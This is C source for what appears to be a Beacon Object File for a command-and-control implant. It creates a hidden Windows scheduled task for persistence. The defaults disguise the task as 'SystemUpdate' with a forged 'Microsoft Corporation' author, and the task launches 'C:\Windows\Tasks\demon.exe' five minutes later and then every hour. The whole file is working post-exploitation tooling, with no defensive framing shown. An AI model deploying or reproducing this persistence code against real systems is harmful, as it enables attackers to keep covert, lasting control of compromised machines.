#include <windows.h>
#include <stdio.h>
#include "beacon.h"
#include "taskschd.h"

// COM/Task Scheduler imports
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoInitializeEx(LPVOID, DWORD);
DECLSPEC_IMPORT VOID WINAPI OLE32$CoUninitialize();
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoCreateInstance(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID*);
DECLSPEC_IMPORT BSTR WINAPI OleAut32$SysAllocString(const OLECHAR*);
DECLSPEC_IMPORT VOID WINAPI OleAut32$SysFreeString(BSTR);
DECLSPEC_IMPORT VOID WINAPI OleAut32$VariantInit(VARIANTARG*);
DECLSPEC_IMPORT HRESULT WINAPI OleAut32$VariantClear(VARIANTARG*);

// String functions
DECLSPEC_IMPORT int WINAPI MSVCRT$sprintf(char*, const char*, ...);
DECLSPEC_IMPORT int WINAPI MSVCRT$swprintf(wchar_t*, const wchar_t*, ...);

// Time functions
DECLSPEC_IMPORT VOID WINAPI KERNEL32$GetLocalTime(LPSYSTEMTIME);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$SystemTimeToFileTime(const SYSTEMTIME*, LPFILETIME);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$FileTimeToSystemTime(const FILETIME*, LPSYSTEMTIME);

void go(char* args, int len) {
    HRESULT hr;
    ITaskService* pService = NULL;
    ITaskFolder* pRootFolder = NULL;
    ITaskDefinition* pTask = NULL;
    IRegistrationInfo* pRegInfo = NULL;
    IPrincipal* pPrincipal = NULL;
    ITaskSettings* pSettings = NULL;
    ITriggerCollection* pTriggerCollection = NULL;
    ITrigger* pTrigger = NULL;
    ITimeTrigger* pTimeTrigger = NULL;
    IRepetitionPattern* pRepetitionPattern = NULL;
    IActionCollection* pActionCollection = NULL;
    IAction* pAction = NULL;
    IExecAction* pExecAction = NULL;
    IRegisteredTask* pRegisteredTask = NULL;

    BSTR bstrTaskName = NULL;
    BSTR bstrExecutable = NULL;
    BSTR bstrStartBoundary = NULL;
    BSTR bstrAuthor = NULL;
    BSTR bstrRoot = NULL;
    BSTR bstrInterval = NULL;
    VARIANT varPassword;
    VARIANT vtEmpty;
    BOOL comInitialized = FALSE;

    SYSTEMTIME st;
    FILETIME ft, ftNew;
    ULARGE_INTEGER uli;
    wchar_t wszStartTime[64];

    // Parse arguments: task_name (z-string), exe_path (z-string), interval (z-string, optional)
    datap parser;
    wchar_t* argTaskName = NULL;
    wchar_t* argExePath = NULL;
    wchar_t* argInterval = NULL;
    int argTaskNameLen = 0;
    int argExePathLen = 0;
    int argIntervalLen = 0;

    BeaconDataParse(&parser, args, len);
    argTaskName = (wchar_t*)BeaconDataExtract(&parser, &argTaskNameLen);
    argExePath  = (wchar_t*)BeaconDataExtract(&parser, &argExePathLen);
    argInterval = (wchar_t*)BeaconDataExtract(&parser, &argIntervalLen);

    // Fall back to defaults when arguments are empty or missing
    wchar_t* taskName = (argTaskName && argTaskNameLen > 1) ? argTaskName : L"SystemUpdate";
    wchar_t* exePath  = (argExePath  && argExePathLen  > 1) ? argExePath  : L"C:\\Windows\\Tasks\\demon.exe";
    wchar_t* interval = (argInterval && argIntervalLen > 1) ? argInterval : L"PT1H";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] Task name : %S\n", taskName);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Executable: %S\n", exePath);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Interval  : %S\n", interval);

    OleAut32$VariantInit(&varPassword);
    OleAut32$VariantInit(&vtEmpty);
    varPassword.vt = VT_EMPTY;
    vtEmpty.vt = VT_EMPTY;

    // Get current local time
    KERNEL32$GetLocalTime(&st);

    // Convert SYSTEMTIME to FILETIME
    KERNEL32$SystemTimeToFileTime(&st, &ft);

    // Convert FILETIME to ULARGE_INTEGER for arithmetic
    uli.LowPart = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;

    // Add 5 minutes (5 * 60 seconds * 10,000,000 100-nanosecond intervals)
    uli.QuadPart += (ULONGLONG)5 * 60 * 10000000;

    // Convert back to FILETIME
    ftNew.dwLowDateTime = uli.LowPart;
    ftNew.dwHighDateTime = uli.HighPart;

    // Convert back to SYSTEMTIME
    KERNEL32$FileTimeToSystemTime(&ftNew, &st);

    // Format as ISO 8601: YYYY-MM-DDTHH:MM:SS
    MSVCRT$swprintf(wszStartTime, L"%04d-%02d-%02dT%02d:%02d:%02d",
                    st.wYear, st.wMonth, st.wDay,
                    st.wHour, st.wMinute, st.wSecond);

    BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheduled start time: %S\n", wszStartTime);

    // Initialize COM
    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CoInitializeEx failed: 0x%x\n", hr);
        goto cleanup;
    }
    comInitialized = TRUE;

    // Create Task Service instance
    hr = OLE32$CoCreateInstance(&CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                 &IID_ITaskService, (void**)&pService);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create Task Service: 0x%x\n", hr);
        goto cleanup;
    }

    // Connect to Task Service
    hr = pService->lpVtbl->Connect(pService, vtEmpty, vtEmpty, vtEmpty, vtEmpty);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to connect to Task Service: 0x%x\n", hr);
        goto cleanup;
    }

    // Get root folder
    bstrRoot = OleAut32$SysAllocString(L"\\");
    hr = pService->lpVtbl->GetFolder(pService, bstrRoot, &pRootFolder);

    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get root folder: 0x%x\n", hr);
        goto cleanup;
    }

    // Create task definition
    hr = pService->lpVtbl->NewTask(pService, 0, &pTask);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create task definition: 0x%x\n", hr);
        goto cleanup;
    }

    // Set registration info
    hr = pTask->lpVtbl->get_RegistrationInfo(pTask, &pRegInfo);
    if (SUCCEEDED(hr)) {
        bstrAuthor = OleAut32$SysAllocString(L"Microsoft Corporation");
        pRegInfo->lpVtbl->put_Author(pRegInfo, bstrAuthor);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[!] Warning: get_RegistrationInfo failed: 0x%x (continuing)\n", hr);
    }

    // Set principal (user context)
    hr = pTask->lpVtbl->get_Principal(pTask, &pPrincipal);
    if (SUCCEEDED(hr)) {
        pPrincipal->lpVtbl->put_LogonType(pPrincipal, TASK_LOGON_INTERACTIVE_TOKEN);
        pPrincipal->lpVtbl->put_RunLevel(pPrincipal, TASK_RUNLEVEL_LUA);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[!] Warning: get_Principal failed: 0x%x (continuing)\n", hr);
    }

    // Set task settings
    hr = pTask->lpVtbl->get_Settings(pTask, &pSettings);
    if (SUCCEEDED(hr)) {
        pSettings->lpVtbl->put_StartWhenAvailable(pSettings, VARIANT_TRUE);
        pSettings->lpVtbl->put_DisallowStartIfOnBatteries(pSettings, VARIANT_FALSE);
    }

    // Create time trigger
    hr = pTask->lpVtbl->get_Triggers(pTask, &pTriggerCollection);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get trigger collection: 0x%x\n", hr);
        goto cleanup;
    }

    hr = pTriggerCollection->lpVtbl->Create(pTriggerCollection, TASK_TRIGGER_TIME, &pTrigger);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create trigger: 0x%x\n", hr);
        goto cleanup;
    }

    hr = pTrigger->lpVtbl->QueryInterface(pTrigger, &IID_ITimeTrigger, (void**)&pTimeTrigger);
    if (SUCCEEDED(hr)) {
        // Set the start time
        bstrStartBoundary = OleAut32$SysAllocString(wszStartTime);
        pTimeTrigger->lpVtbl->put_StartBoundary(pTimeTrigger, bstrStartBoundary);
        pTimeTrigger->lpVtbl->put_Enabled(pTimeTrigger, VARIANT_TRUE);

        // Get the repetition pattern
        hr = pTimeTrigger->lpVtbl->get_Repetition(pTimeTrigger, &pRepetitionPattern);
        if (SUCCEEDED(hr)) {
            bstrInterval = OleAut32$SysAllocString(interval);
            pRepetitionPattern->lpVtbl->put_Interval(pRepetitionPattern, bstrInterval);
            pRepetitionPattern->lpVtbl->put_StopAtDurationEnd(pRepetitionPattern, VARIANT_FALSE);
        }
    }

    // Create exec action
    hr = pTask->lpVtbl->get_Actions(pTask, &pActionCollection);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get action collection: 0x%x\n", hr);
        goto cleanup;
    }

    hr = pActionCollection->lpVtbl->Create(pActionCollection, TASK_ACTION_EXEC, &pAction);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create action: 0x%x\n", hr);
        goto cleanup;
    }

    hr = pAction->lpVtbl->QueryInterface(pAction, &IID_IExecAction, (void**)&pExecAction);
    if (SUCCEEDED(hr)) {
        bstrExecutable = OleAut32$SysAllocString(exePath);
        pExecAction->lpVtbl->put_Path(pExecAction, bstrExecutable);
    }

    // Register the task
    bstrTaskName = OleAut32$SysAllocString(taskName);

    hr = pRootFolder->lpVtbl->RegisterTaskDefinition(
        pRootFolder,
        bstrTaskName,
        pTask,
        TASK_CREATE_OR_UPDATE,
        vtEmpty,
        vtEmpty,
        TASK_LOGON_INTERACTIVE_TOKEN,
        vtEmpty,
        &pRegisteredTask
    );

    if (SUCCEEDED(hr)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Scheduled task '%S' created successfully\n", taskName);
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Executable: %S\n", exePath);
        BeaconPrintf(CALLBACK_OUTPUT, "[+] First execution in 5 minutes, then every %S\n", interval);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to register task: 0x%x\n", hr);
    }

cleanup:
    // Cleanup COM objects
    if (pRegisteredTask) pRegisteredTask->lpVtbl->Release(pRegisteredTask);
    if (pExecAction) pExecAction->lpVtbl->Release(pExecAction);
    if (pAction) pAction->lpVtbl->Release(pAction);
    if (pActionCollection) pActionCollection->lpVtbl->Release(pActionCollection);
    if (pRepetitionPattern) pRepetitionPattern->lpVtbl->Release(pRepetitionPattern);
    if (pTimeTrigger) pTimeTrigger->lpVtbl->Release(pTimeTrigger);
    if (pTrigger) pTrigger->lpVtbl->Release(pTrigger);
    if (pTriggerCollection) pTriggerCollection->lpVtbl->Release(pTriggerCollection);
    if (pSettings) pSettings->lpVtbl->Release(pSettings);
    if (pPrincipal) pPrincipal->lpVtbl->Release(pPrincipal);
    if (pRegInfo) pRegInfo->lpVtbl->Release(pRegInfo);
    if (pTask) pTask->lpVtbl->Release(pTask);
    if (pRootFolder) pRootFolder->lpVtbl->Release(pRootFolder);
    if (pService) pService->lpVtbl->Release(pService);

    // Cleanup BSTRs
    if (bstrTaskName) OleAut32$SysFreeString(bstrTaskName);
    if (bstrExecutable) OleAut32$SysFreeString(bstrExecutable);
    if (bstrStartBoundary) OleAut32$SysFreeString(bstrStartBoundary);
    if (bstrAuthor) OleAut32$SysFreeString(bstrAuthor);
    if (bstrRoot) OleAut32$SysFreeString(bstrRoot);
    if (bstrInterval) OleAut32$SysFreeString(bstrInterval);

    OleAut32$VariantClear(&varPassword);
    OleAut32$VariantClear(&vtEmpty);

    if (comInitialized) {
        OLE32$CoUninitialize();
    }
}
